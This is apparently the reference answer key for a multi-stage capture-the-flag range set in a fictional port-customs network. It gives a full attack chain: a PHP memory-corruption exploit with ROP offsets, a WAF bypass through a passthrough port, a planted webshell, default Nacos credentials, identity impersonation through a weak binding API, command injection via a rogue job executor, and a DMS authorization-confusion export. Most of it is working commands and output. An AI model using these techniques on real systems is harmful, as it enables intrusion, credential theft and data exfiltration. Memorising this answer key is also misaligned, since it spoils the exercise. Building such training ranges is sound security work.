# L5-port-customs 参考答案

> 基线：（2026-11-08）全新环境零修改实测，四旗全链纯选手视角打通。
> IP 以 （10.204.35.x）为例，实际按轮次变化；flag 值每轮随机化。
> 入口只暴露网关 `10.204.x.2`，经平台 WireGuard 接入（AllowedIPs 仅网关 /32）。
> 环境内**没有任何页面提示 8080 端口**——直传通道需要自己发现（见 §1.3）。

## 0. 侦察（入口网关）

### 0.1 端口扫描

```
$ for p in 20-9000 常见段; do nmap -p- 10.204.35.2; done
PORT      STATE SERVICE
80/tcp    open  http
8080/tcp  open  http-proxy
```

两个端口都在**同一个 tengine** 上。此时你还不知道它们的区别——这正是赛题的第一道推理题。

### 0.2 Web 面侦察

- `/`：华洋港务云申报门户（单证预录入与附件上传系统 v2.0）
- `/announcements`：
  - `2026-06: PHP 8.5.11 升级完成，已消除历史风险`（版本线索 + "历史风险"叙事）
  - `2026-03: 附件上传接口升级至 v2，API 通道 /api/v2/attachment/ 同步开放；旧 v1 移动端上传通道同日起停用维护`
    ——**v2 API 路径是公开信息**（这是合规发现途径），但公告里没有提任何端口/直传/豁免字样。
- `/diag.php`（关键页）：
  ```
  PHP Version: 8.5.11
  Server: Apache/2.4.58 (Ubuntu)
  memory_limit: 128M / post_max_size: 8M / upload_max_filesize: 2M
  session.upload_progress: enabled
  PHP build: source-compiled php-8.5.11 (-O2 -g -fno-omit-frame-pointer -fcf-protection=none)
  layout stabilizer: LD_PRELOAD=libcrypto.so.3
  --- incident calibration dump (sec ticket PHP-2026-031, retained) ---
  zval_ptr_dtor            0x79b22b
  zif_system               0x5933e0
  pivot jump_fcontext+0x2e 0x62e84e
  pop rdi                  0x3549a7
  pop rsi                  0x19af03
  ret                      0x3549a8
  heap arenas: 2MiB-aligned; candidate enumeration from leak buckets required
  ```
  这份"应急响应校准留存"给了全部符号偏移与堆布局提示——**这是利用链的钥匙**：
  PHP 是源码自编译（非官方包），官方 build 的偏移表不适用，环境内只有这里能拿到。

  **校准块自校验（v45 起，防复发的保险）**：`GET /diag.php?selftest=1` 输出五行——
  本进程 libphp 基址、2MiB 对齐、三个 gadget 的机器码签名（pop_rdi/ret、pop_rsi、
  zval_ptr_dtor）。全部 `ok` 才说明校准块与运行中二进制一致；任何一个 `bad`
  都意味着校准块不可信，必须以 BUILD-MANIFEST 的 sha256 反汇编自证。**打 F1 前先看
  这五行**，30 秒排除"常量看似对但打不通"这一整类事故（历史上真实发生过：
  pop rdi 曾被抄成 0x354a9a7，导致全桶不中+时间侧信道全灭的 2.5 小时排障）。

### 0.3 WAF 基线行为

- `sqlmap` UA → 403；`$(id)` 注入形状 → 403；带 `&password=` 形状的请求串 → 403
  （雷池语义检测真实在工作——后文 webshell 阶段会再撞上它）。
- `/api/v2/attachment/upload.php` 在 :80 上**不触发拦截**（业务豁免路径）。

## 1. F1：PHP 引擎内存破坏 → RCE → portal-flag

**攻击面**：题面已给方向——PHP 8.5.11 引擎本身（CVE-2026-109618/109619），
需要"找到 WAF 豁免通道并适配公开利用链"。公开利用链（52704 形态）= 会话态跨请求链（OOM 泄露）
+ 内存破坏 RCE 汇，需要 Apache 的 **100-continue = worker 已接受**语义来做 worker 池发现。

### 1.1 通道对比实验（发现"豁免通道"的过程）

先在自然的 :80 上跑利用链（携带 diag.php 偏移）：

```
$ python3 52704.py --host 10.204.35.2 --port 80 --path /api/v2/attachment/upload.php \
    --zval-ptr-dtor-offset 0x79b22b --zif-system-offset 0x5933e0 \
    --pivot-offset 0x62e84e --pop-rdi-offset 0x3549a7 \
    --pop-rsi-offset 0x19af03 --ret-offset 0x3549a8 \
    --heap-from-lib-delta 0 --rce 'id>/tmp/x'
[*] accepted holders 25 (auto)
[*] accepted holders 50 (auto)
...（一路涨到 200、300、不收敛）
RuntimeError: worker discovery did not find a ceiling below 512
```

**解读**：:80 是 L7 反代（nginx/tengine）。nginx 对带 `Expect: 100-continue` 的请求
**自己代答 100**，连接被反代挂起而不是交给 Apache worker——"已接受"信号失真，
worker 池发现永远不封顶。**这个失败不是噪音，是通道证据。**

回头看你扫描到的另一个端口：`:8080` 返回**同一个门户首页**——同一后端的第二条通道。
在 :8080 上重跑，worker 发现立刻收敛：

```
$ python3 52704.py --host 10.204.35.2 --port 8080 --path /api/v2/attachment/upload.php …
[*] accepted holders 25/150 parallel … 150/150 parallel
[+] discovered MaxRequestWorkers=150
[+] overlong Set-Cookie disclosure reproduced
[+] dominant=0x7af21b99b22b count=219 libphp_candidate=0x7af21b200000
[+] 2MiB pointer buckets: [('0x7af21ac00000', 1134), ('0x7af21b800000', 219), …]
```

:8080 是 tengine 的 **stream 层（L4）透传**：不做 HTTP 解析、不过语义检测、
保留 Apache 的原始 100-continue 语义——这就是"豁免通道"的真身。

### 1.2 堆基址枚举

泄露给出 `libphp_candidate` 与 2MiB 桶清单，但堆基址随 ASLR 落桶。做法：逐桶试
（按与已知可用 delta 0x2200000 的接近程度排序，正负桶都试），直到 RCE 验证：

```bash
# driver 脚本会先跑一次 delta=0 拿桶清单，再全桶扫描
RCE_CMD="echo '<?=\`$_GET[1]\`?>'>/var/www/html/s.php" \
  python3 driver3.py 10.204.35.2 8080
```

> **先读踩坑 ④ 再动手**：不要在这一轮环境上先做任何 OOM/快扫探针实验——
> 探针会污染 worker heap，使后续全链的 sink 落点全部失效（三轮对照实测）。
> 正确姿势就是上面这一条：一轮泄露 → 立即同轮枚举。

**踩坑 ①（载具长度）**：RCE 命令在 exploit 内部要 `command+"\x00"` 封装，
**实际上限 47 字节**。`echo '<?=system($_GET[1])?>'>/var/www/html/s.php`（48 字节）会超限。
42 字节反引号变体实测可用：

```
echo '<?=`$_GET[1]`?>'>/var/www/html/s.php      # 42 字节 ✓（反引号=shell_exec，<?= 回显）
```

**踩坑 ②（"未验证"≠失败）**：自定义载具没有内置验证 URL，exploit 报
`composed leak-to-RCE payload delivered; execution unverified` 是正常的——
**先去取 webshell 再下结论**：

```
$ curl "http://10.204.35.2:8080/s.php?1=id"
uid=33(www-data) gid=33(groups) …
```

**踩坑 ③（泄露抖动）**：偶发首次泄露失败（ASLR 抖动）——重跑一次即可，
泄露阶段本身只要 ~40 秒。

**踩坑 ④（校准常量错误 + 探针污染——两个都会让全桶全 miss）**：

先说**曾真实发生过的教训**（2026-11-09 排障实录，v39 轮修复）：diag.php 校准块曾把
`pop rdi` 写成 `0x354a9a7`（多一个 a）、`ret` 写成 `0x354a8`（丢一位）——真值是
`0x3549a7` / `0x3549a8`（libphp 静态反汇编钉死：`3549a7: pop %rdi; 3549a8: ret`；
且 ret=pop_rdi+1 的相邻关系与 exploit 自带默认值形态一致，可互证）。按坏常量打，
ROP 在第一个 gadget 就跳飞——**泄露正常、walk oracle 正常、全桶不中、时间侧信道全灭**，
一切下游现象都由这一个坏常量解释。选手侧的两道自检（应掌握）：
1. **拿环境内泄露自检常量**：`dominant` 指针簇就是 zval_ptr_dtor 的运行时地址，
   `dominant − libphp_candidate` 应恰等于 diag 给出的 zval_ptr_dtor 偏移，对不上
   立刻翻车报警；其余偏移可按 BUILD-MANIFEST 的 libphp sha256 拉同源二进制反汇编复核；
2. **交叉验证来源**："环境内文档给的常量"与"工具默认值/相邻 gadget 关系"矛盾时，
   以反汇编为准。

再说**探针污染**（叠加因素，独立实测确认）：sink 落点（`--rce-block-offset` 对应的
heap page）**由 A1/B1 两阶段请求在 worker heap 上的分配序列决定，对扫描历史高度敏感**。
同一镜像 digest、同一配置、同一原版工具链的三轮对照：

- 全新环境 + 原版七桶枚举（一轮泄露 → 立即逐桶全链）→ **命中**（`uid=33` webshell 落地）；
- 同一环境被 ~70 桶全链 + 每桶 32 个 block 栅格值 + 每发 6 MB 的 sink-only 快速探针
  轰击过（累计 14 GB 流量）之后 → **同样形状的全链 7 桶全 miss**，且 B1 出现
  干净轮从未有过的 `normal-size cookie` 变形（泄露阶段开始失真）。

原因：每一发探针都会在 150 个 worker 的 heap 里留下分配/释放痕迹，**重塑后续所有
请求的 arena 状态**——探针越多，sink 真实落点离干净布局越远。你会观察到"oracle 还是
准的，但命中点不见了"，本质是**地图被探针自己改写了**。自证信号：本地编译同源 PHP
实测 block_offset 常数与 docstring 不一致（如 0x5B400 vs 0x5C400 的 1 页栅格差），
正说明该常数是分配历史敏感的，而不是环境固有值。

**注意**：

1. **先自检常量再扫桶**（上面两道自检）——坏常量下任何扫描都是浪费；
2. **快扫探针与正式全链不可混用同一环境**——探针轮得到的"落点几何"对后续全链无效；
3. 打全链前**不要**在这轮环境上做过任何 OOM/探针实验；一轮泄露 → 立即同轮枚举；
4. 若已把环境打脏：**reset 环境重打**（干净布局下原版枚举 ~2 分钟内命中）远比在污染
   环境里做栅格反推便宜；
5. 例外：纯被动解析（只读既有响应、不触发服务端分配）的工具才可在全链前使用——
   凡是会触发服务端 OOM/大分配的都算污染源。

### 1.3 远程控制与flag获取

webshell 在 **:80 与 :8080 都可执行**（同一后端），但有一条实测纪律：

> 带 `&password=`、`&user=` 等形状的命令串在 **:80 会被 WAF 403**（语义检测）；
> **持续操控一律走 :8080**（豁免通道），只有无形状风险的动作才走 :80。

```
$ curl -s --get --data-urlencode "1=cat /opt/flags/*" http://10.204.35.2:8080/s.php
ba86890a773d82a5ef710a61dd4b20af09d79e28a7f5bc2f2284bfce78f98779     ← F1
```

### 1.4 内网侦察（为 F2 铺路）

```
$ curl …/s.php?1=ip a          → 可见 tun0（169.254.11.x）——办公区在 VPN 后面
$ curl …/s.php?1=cat /proc/net/dev → tun0 有流量（portal-sync 常驻）
$ curl …/s.php?1=cat ~/.my.cnf → [client] host=10.204.35.19（portal-db 免密）
$ curl …/s.php?1=which curl mysql smbclient → 全部可用
```

## 2. F2：影子绑定身份冒充 → OA 交接包 → office-flag

### 2.1 三源拼身份

| # | 来源 | 取得 |
|---|---|---|
| 1 | fileshare SMB `//10.204.35.36/public`（portal 上 `smbclient -N`）`2025档案区/2025年度通讯录归档.csv` | `6631,孙梅,综合管理部,档案主管,138****,sunmei@hyport.cn` |
| 2 | portal-db（webshell 里 `mysql --defaults-extra-file=~/.my.cnf -h10.204.35.19 portal`）`declarations` 表 | 完整旧手机号 **13800001234** |
| 3 | fileshare `全员公告归档/换绑通知` | "138\*\*\*\*1234 → 139\*\*\*\*5678，旧号 30 天后停用"——**尾号 1234 互证** |

旁证（可选）：wiki `mobile-deprecation` 页与 mail 停用通知说明"旧 App 已停用但服务端接口下线排期中"；
fileshare `IT部门归档/移动端发布归档/旧App接口对接文档.md` 直接给出旧接口服务形态。

**干扰项**：OA 当前工号域有 `8841→liuna` 的重号记录——只有 sunmei 链路三源自洽。

### 2.2 影子 API 链

```bash
# 1) IAM 旧 App 弱校验绑定（姓名+旧手机号即可签发一次性凭据）
BID=$(curl -s -X POST http://10.204.35.35:8080/api/v1/mobile/bindings \
  -d '{"phone":"13800001234","name":"sunmei"}' | grep -oE '[0-9a-f-]{36}')
# → binding_id（one_time，10 分钟有效）

# 2) OA 兑换影子会话（purpose=维护类代录入的用途值——wiki interface-changes 页只给
#    "维护类需走维护用途"的语义，值靠词义映射得 maintenance；传错时 OA 报错自带值域可纠偏）
SESS=$(curl -s -X POST http://10.204.35.34:8080/api/v1/session/on-be-half \
  -H 'Content-Type: application/json' \
  -d "{\"binding_id\":\"$BID\",\"purpose\":\"maintenance\"}")
# → session_token；resolved_username=sunmei, resolved_employee_no=6631,
#   resolved_via=oa-legacy-employee-table   ← 身份错位根因直接写在响应里：
#   OA 用【旧工号域】解析受理人，6631 在旧域仍属 sunmei

# 3) 导出 H-2 交接包
curl -s -X POST http://10.204.35.34:8080/api/v1/handover/H-2/export \
  -H "Cookie: session=<session_token>"
```

H-2 导出物：**office_flag** `e6564526…` + `dms_materials.secret_id`
（`dms-sec-7a3f…`，F4 材料，**严格一次性**）+ 蜜饵（rpt_archive 只读账号，无用）。

## 3. F3：bastion 证书 → opsdesk → 调度平台接管 → prod-flag

### 3.1 堡垒机证书与代填通道

**通道发现（v45 起不再靠猜）**：`GET http://<bastion>:8080/` 返回完整 API 索引
（login/assets/connect/execute/sessions/audit 逐一说明）；且 OA bastion-reg 响应的
cert_note"后续步骤"直接列出四个端点与 X-Session 用法。

```bash
# 1) OA 会话内申请（值班通道自动签发——wiki bastion-migration 页有"两步制"说明）
curl -s -X POST http://10.204.35.34:8080/api/v1/bastion-reg \
  -H "Cookie: session=<OA token>" -H 'Content-Type: application/json' \
  -d '{"reason":"档案系统季度审计"}'
# → cert_fingerprint: 956c43f34ff9c15f…（已登记到生产堡垒机；cert_note 含后续步骤）

# 2) 堡垒机登录
curl -s -X POST http://10.204.35.40:8080/api/login \
  -d '{"cert_fingerprint":"956c43f3…"}'
# → session_id: sess-…（后续用 X-Session 头，不是 Cookie——实测踩坑）

# 3) 一票一命令（每张 ticket 只能执行一条命令，5 分钟有效）
TICK=$(curl -s -X POST http://10.204.35.40:8080/api/connect \
  -H 'X-Session: sess-…' -d '{"target":"opsdesk"}' | grep -oE 'tick-[a-f0-9]+')
curl -s -X POST http://10.204.35.40:8080/api/execute \
  -H 'X-Session: sess-…' \
  -d "{\"ticket_id\":\"$TICK\",\"command\":\"id\"}"
# → uid=1000(ops)（凭据不回显：bastion 用自己容器内的 SSH 私钥真连 opsdesk）
```

**踩坑 ⑤a（代填通道禁双引号）**：命令里出现 `"` 会被拒，报错自解释——
"自研代填通道在 JSON 报文层存在转义缺陷…请改用单引号"（4A 反模式叙事的一部分）。
**合规绕法**：需要双引号的复杂命令（如 DMS 的 JSON 体）先把整段脚本 base64，
经一票一命令 `echo '<b64>' > /tmp/x.b64; base64 -d …; sh …` 落地后本地执行
（F4 用的就是这个路径）。

**踩坑 ⑤（WAF 撞墙）**：上表中带 `-d '{"target":…}'` 这类含 `&`/`password` 形状的命令，
经 portal webshell 的 **:80** 转发会被 WAF 403——**所有 webshell 转发流量走 :8080**。

### 3.2 令牌泄漏与武器搬运

```bash
# 4) opsdesk 上读 Nacos（默认凭据——真实事故形态）
curl -s -X POST 'http://10.204.35.50:8848/nacos/v1/auth/login' \
  -d 'username=nacos&password=nacos'        # → accessToken
curl -s "http://10.204.35.50:8848/nacos/v1/cs/configs?dataId=jobsrv.yaml&group=DEFAULT_GROUP&accessToken=<tok>"
# 关键行：
#   xxl.job.accessToken: l5-jobsrv-token-2026      ← 注册令牌（F3 通行证）
#   executorGroups: tide-managed（2026-09 启用）     ← 托管名（旧名 tide-probe-worker 已退役）
#   allowedPort: 9999（注册地址校验）
```

```bash
# 5) 取退役执行器包（F3 武器库）
smbclient //10.204.35.36/public -N -c \
  "cd IT部门归档/退役执行器包/tide-probe-worker-1.2; get executor.py /tmp/executor.py"
# executor.py = 自注册客户端：--app-name/--token/--advertise/--jobsrv/--diag
# （退役执行器包 README/docstring 只给注册形态与历史名，并注明 registryKey 须从调度平台侧取得；
#  迁移通知同样只指路配置中心——分组名 tide-managed 唯一来源是 Nacos jobsrv.yaml 的 executorGroups）
```

**搬运**：把 executor.py（5761B，base64 后 7684B）**分 4 段**经一票一命令写入 opsdesk
（单条命令 ≤8192B 但 URL 过长会被网关缓冲拒掉，分段 2560B 实测稳），
组装后校验 md5 再启动：

```bash
# 6) 注册为托管名 + 心跳 + --diag 载荷
nohup python3 /tmp/executor.py --jobsrv 10.204.35.51 --advertise 10.204.35.54 \
  --app-name tide-managed --token l5-jobsrv-token-2026 \
  --diag 'cat /opt/flags/prod-flag.txt' &
# 心跳/注册 → code 200；作业周期 connect→transfer 报成功、verify 报失败（带 diag 上报）
```

### 3.3 缺陷③+④ 闭合与取旗

3 个**不同 attempt** 的 verify 失败后，jobsrv 的托管恢复武装——把执行器上报的
`diagnostics` **原样拼接**进恢复命令：
`/opt/tide/run-managed.sh --job ledger-sync-probe --diag 'cat /opt/flags/prod-flag.txt'`。
控制台暴露恢复记录（含 flag 与 F4 材料）：

```bash
curl -s http://10.204.35.51:9000/api/v1/console
# → managed_recoveries[0].flag        = 6141f32d…  ← F3
#   managed_recoveries[0].dms_role_id = l5-dms-role-ledger-export   ← F4 材料
```

等待时间：作业每分钟触发，三次失败约 3-4 分钟出恢复记录。
（legacy-db 的 `jobsrv_keys` 表里还有令牌的库内副本——冗余设计，正常链路用不到。）

## 4. F4：DMS 组合漏洞链 → core-flag

**材料会师**：F2 的 secret_id（一次性）+ F3 的 role_id + opsdesk `/opt/dms-client/`
mTLS 证书三件套（运维共享工作机留服务凭据的反模式）。

**踩坑 ⑥（EC 私钥格式）**：curl/OpenSSL 3 拒绝 EC 传统格式，先转 PKCS#8：

```bash
openssl pkcs8 -topk8 -nocrypt -in /opt/dms-client/client.key -out /tmp/k.pem
```

**踩坑 ⑦（一次性纪律、预检与自愈——v45 起凭据池化）**：secret 严格一次性、
token TTL 1h、grant TTL 1h。**先预检再消耗**（非消耗校验入口，不消耗 secret 不发 token）：

```bash
# 0) 凭据预检：同一套校验与错误语义，不消耗 secret_id、不发 token
curl -sk --cert $C/client.crt --key /tmp/k.pem \
  -X POST $D:8443/api/v1/auth/approle/precheck \
  -d '{"role_id":"…","secret_id":"…"}'   # valid:true 才继续
```

**一次手误不再废一轮（v45 实测自愈路径）**：每次 H-2 导出发放**凭据池中的不同凭证**
（连续导出依次发池成员 1、2、3…）。若把一个 secret 消耗掉（正式认证成功但中途断链）：
DMS 的报错会直接给指引——"secret_id 已消耗（一次性凭证；**如需新凭证请重新导出交接包**）"，
**回 OA 重新导出 H-2 拿下一个池成员**即可继续，无需重置环境。v45 全链实测：
烧掉成员1 → 报消耗+指引 → 重导出拿成员3 → precheck valid → 六步拿旗。

**踩坑 ⑧（先查语义再动手——docs 只是 API 手册，不是攻略）**：settlement 的
`/api/v1/namespace-map` 公开可查：`B-2025-0117-K7QF` 老实体=华洋船代，
**新系统同号占用=华洋港务，sensitive=true**——这就是"跨法人同号"陷阱的明示；
财务共享中心《2026Q3_对账口径说明》（fileshare departments share）：
"对账口径以 DMS 台账（2024 聚合口径）为准；**历史批次沿用导入时口径**"。
DMS `/api/v1/docs` 只给端点/参数格式（v42 起授权语义、解析规则、凭证覆盖均不在文档中）——
错误 A/B 的语义要靠上面的散件拼出来：namespace-map（同号事实）+ 口径说明（沿用导入时口径）
+ legacy-db `namespace_map`（权威映射）+ `batch_coverage`（K7QF 有凭证覆盖）。

七步组合（0 预检 + 六步；错误 A：裸批次号按"口径当前指向的命名空间"解析，不按声明实体；
错误 B：导出执行器继承工作簿授权，不重验实际解析资源）：

```bash
D=https://10.204.35.56; C=/opt/dms-client

# 1) AppRole 认证（:8443 mTLS 应用通道）
TOK=$(curl -sk --cert $C/client.crt --key /tmp/k.pem \
  -X POST $D:8443/api/v1/auth/approle \
  -d '{"role_id":"l5-dms-role-ledger-export","secret_id":"dms-sec-7a3f…"}' \
  | sed -n 's/.*"token" *: *"\([^"]*\)".*/\1/p')

# 2) 建 SD 口径工作簿（声明面干净——船代科目 + 船代归档批次）
WB=$(curl -sk -X POST $D:8080/api/v1/workbooks \
  -d '{"name":"V2","subjects":["SD-101","SD-102"],"mounted_batch":"SD:B-2025-0117-K7QF"}')
WBID=<workbook_id>

# 3) 拿免审批 grant（声明面通过 → delegation-auto 自动签发）
G=$(curl -sk -X POST $D:8080/api/v1/tickets -d "{\"workbook_id\":\"$WBID\"}")
GID=<grant_id>

# 4) 同名 upsert 把口径重定义为 GW（upsert 复用同一对象——定向构造）
curl -sk -X POST $D:8080/api/v1/workbooks \
  -d '{"name":"V2","subjects":["GW-201","GW-202"],"mounted_batch":"SD:B-2025-0117-K7QF"}'

# 5) legacy-carry：裸批次号按【口径现在指向的 GW 命名空间】解析 → 错绑港务高敏同号批次
curl -sk -X POST $D:8080/api/v1/workbooks/$WBID/legacy-carry \
  -d '{"batch_no":"B-2025-0117-K7QF"}'
# → resolution.namespace="GW", namespace_entity="华洋港务"（错绑实锤）

# 6) 导出（执行器继承工作簿授权——错误 B）
curl -sk --cert $C/client.crt --key /tmp/k.pem -X POST $D:8443/api/v1/exports \
  -H "Authorization: Bearer $TOK" \
  -d "{\"grant_id\":\"$GID\",\"idempotency_key\":\"v32-<unixtime>\"}"
```

产物 3 行（row_count=3），C 列：

```
cred_ledger:GW:B-2025-0117-K7QF:r1:83f5b452876ed165801b33a1a533bb91…  ← F4
cred_ledger:GW:B-2025-0117-K7QF:r2:…
cred_ledger:GW:B-2025-0117-K7QF:r3:…
```

导出响应很长，**落盘后 `grep -oE '[a-f0-9]{64}'` 取旗**最稳。

## 5. 诱饵与陷阱（不应走的路）

- **settle-front-02"结算前置"（.57）**：bastion 资产列表 + routes.txt 半真配合，
  实为 **AlterHive LLM 蜜罐**（:2222 弱口令 123456 放行 → 影子 root shell）。
  蜜罐里的一切都是假的（192.168.56.0/24 影子世界），且**同一条复杂命令第二次执行的
  输出会换成 LLM 渲染的变体**——不要被"环境不稳定"的假象骗进去；
  nmap 类输出受事实守卫约束不会编造端口。每条命令都在给评分引擎喂证据。
  蜜罐不是任何一旗的必经之路，识破即止损。
- `8841→liuna` 重号干扰（只有 sunmei 链三源自洽）；
- H-2 里的 rpt_archive 只读账号（核心报表蜜饵，无旗）；
- legacy-db `dms_legacy`（退役 approle，secret 已耗尽）/ `db_backup_2024`（全假凭据）；
- DMS 旧 `voucher-summary` 报表 → 410 Gone；
- mail 里的钓鱼附件与 backup-vpn.ovpn（无可用凭据）；
- wiki 的 10.77.4.0/24"旧备份网段"（不存在——真实隐藏段是 opsdesk 第二腿直连）;
- DMS 直投高敏工单（升 Owner 审批驳回）；无证书的 bastion 登录（401）。

## 6. 防火墙与网络通联（实测矩阵）

| 源 → 目标 | 结果 |
|---|---|
| 选手 → tengine:80/8080 | 200/200（唯一暴露面）|
| 选手 → 其它任何 IP | 不可路由（entry-only）|
| WAF(:80) sqlmap UA / `$(id)` / `&password=` 形状 | 403 |
| portal → office（tun0）→ oa/iam/SMB/wiki/mail | 200（办公区唯一通路）|
| opsdesk → coredb:3306 | blocked（不在 gw_core 白名单——防跳关）|
| monitor/dms/jobsrv → coredb:3306 | 白名单放行 |
| opsdesk → jobsrv:9000 / dms / confcenter / ah-prod | 通（prod 段内）|
| opsdesk → hidden 段 legacy-db:23306 | 通（第二腿直连，无网关）|
| ah-prod → 外网 | 仅 LLM 端点 443 白名单（其余 drop）|
